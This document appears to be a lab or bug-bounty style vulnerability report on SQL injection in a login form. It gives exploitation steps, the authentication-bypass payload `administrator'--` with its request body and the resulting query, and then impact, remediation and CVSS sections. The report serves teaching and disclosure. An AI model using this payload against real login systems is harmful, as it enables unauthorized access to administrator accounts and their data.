# Title: SQL Injection in Login Form Allowing Authentication Bypass

## Description
The application is vulnerable to SQL Injection in the login functionality. The `username` parameter submitted by the user is concatenated directly into the authentication SQL query without parameterization.

The application executes the following query to validate credentials:

```sql
SELECT * FROM users WHERE username = 'wiener' AND password = 'peter'
```

By injecting SQL syntax into the `username` field, an attacker can comment out the password check entirely and log in as any user — including the `administrator` — without knowing the password.

## Steps to Exploit
1. Navigate to the login page (`/login`).
2. Enter the username `administrator'--` and any value in the password field.
3. Intercept the request using Burp Suite (optional).
4. Submit the request.
5. Observe that authentication succeeds and the session is established as the `administrator` user.

## Proof of Concept

**Payload (username field):**
```
administrator'--
```

**Request body:**
```
username=administrator'--&password=anything
```

**Original Query:**
```sql
SELECT * FROM users WHERE username = 'administrator' AND password = 'anything'
```

**Modified Query:**
```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = 'anything'
```

The `'` closes the username string and `--` comments out the remainder of the query, so the password comparison is never evaluated. The application logs the attacker in as `administrator`.

![0201](images/0201.png)

![0202](images/0202.png)

## Impact
- Complete authentication bypass.
- Unauthorized access to privileged administrator accounts.
- Full compromise of account confidentiality and integrity.
- Ability to perform any action available to the impersonated user (data theft, account deletion, configuration changes).
- Severe loss of trust and potential regulatory/compliance consequences.

## Mitigation / Remediation
1. Use parameterized queries (prepared statements) for all authentication logic.
2. Never concatenate user input into SQL statements.
3. Enforce strong, hashed password verification handled in application logic, not via raw SQL string matching.
4. Apply the principle of least privilege to database accounts.
5. Implement secure coding practices and regular code reviews.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely through a web request.
- **Attack Complexity: Low** — A single well-known payload is sufficient.
- **Privileges Required: None** — No authentication needed to exploit.
- **User Interaction: None** — No user action required.
- **Scope: Unchanged** — Impact contained within the application.
- **Confidentiality Impact: High** — Full access to the administrator account and its data.
- **Integrity Impact: High** — Attacker can modify any data accessible to the admin.
- **Availability Impact: High** — Attacker can delete users/data, disrupting service.
